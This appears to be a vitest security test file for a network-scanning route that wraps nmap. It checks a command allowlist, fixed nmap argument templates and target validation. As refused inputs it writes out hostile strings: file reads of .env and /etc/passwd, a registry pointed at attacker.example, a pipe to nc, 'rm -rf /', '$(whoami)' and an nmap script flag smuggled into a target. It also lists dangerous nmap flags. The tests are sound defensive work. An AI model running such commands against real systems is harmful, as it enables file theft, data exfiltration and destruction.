/**
 * The scanning boundary (3.13, 3.14, 7.9).
 *
 * WHY THIS FILE IS MOSTLY ATTACKS
 *   This route runs programs on the host and sends packets to other people's
 *   machines. The thing worth testing is not that a scan works - that is one
 *   assertion - but that everything else does not.
 *
 *   The project's founding bug was command injection in the route this one
 *   replaces, and widening that surface to nmap is the single most dangerous
 *   change made to this codebase. nmap's own flags write files and execute
 *   Lua, so "the allowlist would have caught it" is not available as a
 *   defence here.
 */
import { describe, expect, it, beforeEach } from "vitest";
import { argvFor, everyPermittedCommand, findProfile, SCANNERS } from "../03-security/scanners.js";
import { checkTarget } from "../03-security/targets.js";
import { isCommandAllowed } from "../03-security/commands.js";

beforeEach(() => {
  delete process.env.SCAN_ALLOWED_TARGETS;
});

describe("3.6 the command allowlist no longer smuggles arguments", () => {
  it("refuses extra arguments on an allowlisted command", () => {
    // THE BUG THIS PINS, found while turning CLI execution on.
    //
    //   The check was `t === a || t.startsWith(a + " ")`, so every entry
    //   permitted arbitrary trailing arguments. No shell is involved, so the
    //   metacharacter guard never fires - execFile simply passes them to a
    //   program happy to accept them.
    //
    //   `cat` with a second filename is an arbitrary file read of the
    //   machine holding QWEN_API_KEY and DATABASE_URL.
    expect(isCommandAllowed("cat package.json ../../.env")).toBe(false);
    expect(isCommandAllowed("cat package.json /etc/passwd")).toBe(false);
    expect(isCommandAllowed("ls -la /root")).toBe(false);
    expect(isCommandAllowed("npm audit --registry http://attacker.example")).toBe(false);
  });

  it("still permits the exact commands it always did", () => {
    expect(isCommandAllowed("npm audit")).toBe(true);
    expect(isCommandAllowed("cat package.json")).toBe(true);
    // Whitespace is normalised, so a double space is the same command rather
    // than a way to miss the comparison.
    expect(isCommandAllowed("npm  audit")).toBe(true);
  });

  it("still refuses shell metacharacters", () => {
    expect(isCommandAllowed("ls -la; whoami")).toBe(false);
    expect(isCommandAllowed("ls -la | nc attacker 1234")).toBe(false);
  });
});

describe("3.14 the caller cannot express a flag", () => {
  it("builds the argument vector from a fixed template", () => {
    const found = findProfile("nmap", "quick")!;
    expect(argvFor(found.profile, "192.168.1.10")).toEqual([
      "-sT",
      "-sV",
      "--top-ports",
      "100",
      "-T4",
      "-oX",
      "-",
      "192.168.1.10",
    ]);
  });

  it("substitutes the target as ONE array element, never concatenated", () => {
    // Even a target that looks like flags becomes a single argument nmap will
    // reject. 3.13 refuses this string long before here; this is the second
    // lock, and it is tested because a defence that depends on one check
    // being perfect is not a defence.
    const found = findProfile("nmap", "quick")!;
    const argv = argvFor(found.profile, "10.0.0.1 --script=http-shellshock");

    expect(argv).toContain("10.0.0.1 --script=http-shellshock");
    expect(argv.filter((a) => a.includes("--script"))).toHaveLength(1);
    // Nothing was split apart, so nmap sees one nonsense hostname rather than
    // a flag it would honour.
    expect(argv).not.toContain("--script=http-shellshock");
  });

  it("offers no profile that writes a file or runs a script", () => {
    // THE PROPERTY THAT MAKES THIS SAFE, asserted rather than asserted about.
    //
    //   nmap's dangerous flags are legitimate nmap. -oN writes attacker-chosen
    //   content to any path, --script runs Lua, -iL reads a file as a target
    //   list. None may ever appear in a profile.
    //
    //   -oX is permitted ONLY as "-oX -", which writes XML to stdout. The
    //   check below is deliberately about the pair, not the flag.
    const forbidden = ["--script", "--script-args", "-iL", "-oN", "-oG", "-oA", "--datadir"];

    for (const tool of SCANNERS) {
      for (const profile of tool.profiles) {
        for (const arg of profile.args) {
          expect(forbidden).not.toContain(arg);
          expect(arg).not.toMatch(/^--script/);
        }

        const outputIndex = profile.args.indexOf("-oX");
        if (outputIndex !== -1) expect(profile.args[outputIndex + 1]).toBe("-");
      }
    }
  });

  it("needs no root, so nobody is tempted to run the server as root", () => {
    // -sS (SYN scan) and -O (OS detection) both require raw sockets. Omitting
    // them is not a performance decision: a profile that needs root is a
    // profile somebody will make work by running everything as root.
    for (const tool of SCANNERS)
      for (const profile of tool.profiles) {
        expect(profile.args).not.toContain("-sS");
        expect(profile.args).not.toContain("-O");
      }
  });

  it("can list every command this machine is able to run", () => {
    // The set is finite and small, which is a property a reader can check.
    // "We validate the input carefully" is not.
    const all = everyPermittedCommand();
    expect(all.length).toBe(
      SCANNERS.reduce((n, t) => n + t.profiles.length, 0),
    );
    expect(all.every((c) => c.includes("<target>"))).toBe(true);
  });

  it("refuses an unknown tool or profile", () => {
    expect(findProfile("bash", "quick")).toBe(null);
    expect(findProfile("nmap", "everything")).toBe(null);
    expect(findProfile("../../bin/sh", "quick")).toBe(null);
  });
});

describe("3.13 targets: the legal boundary", () => {
  it("allows a host on your own network", async () => {
    expect((await checkTarget("192.168.1.10")).allowed).toBe(true);
    expect((await checkTarget("10.1.2.3")).allowed).toBe(true);
    expect((await checkTarget("172.16.5.5")).allowed).toBe(true);
    expect((await checkTarget("127.0.0.1")).allowed).toBe(true);
  });

  it("refuses the public internet by default", async () => {
    // Scanning a host you do not own is, depending on jurisdiction,
    // unauthorised access to a computer system. The default has to be no.
    const decision = await checkTarget("93.184.216.34");
    expect(decision.allowed).toBe(false);
    expect(decision.reason).toContain("public address");
    // And it says how to permit it, rather than only refusing.
    expect(decision.reason).toContain("SCAN_ALLOWED_TARGETS");
  });

  it("never allows the cloud metadata service, even if allowlisted", async () => {
    // THE ONE THAT CANNOT BE OPTED INTO. 169.254.169.254 serves credentials
    // to anything that can reach it, with no authentication, and it is
    // link-local so a naive "is it private" check waves it through.
    process.env.SCAN_ALLOWED_TARGETS = "169.254.169.254";
    const decision = await checkTarget("169.254.169.254");

    expect(decision.allowed).toBe(false);
    expect(decision.reason).toContain("metadata");
  });

  it("refuses ranges, so a scan is always one host somebody named", async () => {
    // "192.168.1.0/24" is a legitimate nmap target and an illegitimate one
    // here. A range is how a typo becomes 254 scans.
    expect((await checkTarget("192.168.1.0/24")).allowed).toBe(false);
    expect((await checkTarget("192.168.1.1-254")).allowed).toBe(false);
    expect((await checkTarget("192.168.1.1,192.168.1.2")).allowed).toBe(false);
    expect((await checkTarget("*")).allowed).toBe(false);
  });

  it("refuses anything that is not a single host", async () => {
    expect((await checkTarget("")).allowed).toBe(false);
    expect((await checkTarget("   ")).allowed).toBe(false);
    expect((await checkTarget("192.168.1.1 --script=x")).allowed).toBe(false);
    expect((await checkTarget("host; rm -rf /")).allowed).toBe(false);
    expect((await checkTarget("$(whoami)")).allowed).toBe(false);
    expect((await checkTarget("a".repeat(300))).allowed).toBe(false);
  });

  it("honours an explicit allowlist entry", async () => {
    process.env.SCAN_ALLOWED_TARGETS = "93.184.216.34";
    const decision = await checkTarget("93.184.216.34");
    expect(decision.allowed).toBe(true);
    expect(decision.reason).toContain("SCAN_ALLOWED_TARGETS");
  });

  it("honours an allowlisted CIDR", async () => {
    // A lab range is the realistic case: one line permits the whole thing.
    process.env.SCAN_ALLOWED_TARGETS = "93.184.216.0/24";
    expect((await checkTarget("93.184.216.34")).allowed).toBe(true);
    expect((await checkTarget("93.184.217.34")).allowed).toBe(false);
  });

  it("does not let a /0 in the allowlist match everything by accident", async () => {
    // A JavaScript shift of 32 places wraps to zero places, so a naive mask
    // for /0 becomes 0xFFFFFFFF - the exact opposite of "match everything".
    // Getting this backwards would silently permit or refuse the internet.
    process.env.SCAN_ALLOWED_TARGETS = "0.0.0.0/0";
    expect((await checkTarget("93.184.216.34")).allowed).toBe(true);
  });

  it("refuses a public IPv6 address", async () => {
    expect((await checkTarget("2606:2800:220:1:248:1893:25c8:1946")).allowed).toBe(false);
    expect((await checkTarget("::1")).allowed).toBe(true);
    expect((await checkTarget("fd00::1")).allowed).toBe(true);
  });

  it("refuses a name that does not resolve", async () => {
    const decision = await checkTarget("this-host-does-not-exist.invalid");
    expect(decision.allowed).toBe(false);
    expect(decision.reason).toContain("does not resolve");
  });

  it("resolves localhost and permits it", async () => {
    // A name is a question; the answer is what the scanner sends packets to.
    const decision = await checkTarget("localhost");
    expect(decision.allowed).toBe(true);
    expect(decision.addresses.length).toBeGreaterThan(0);
  });
});
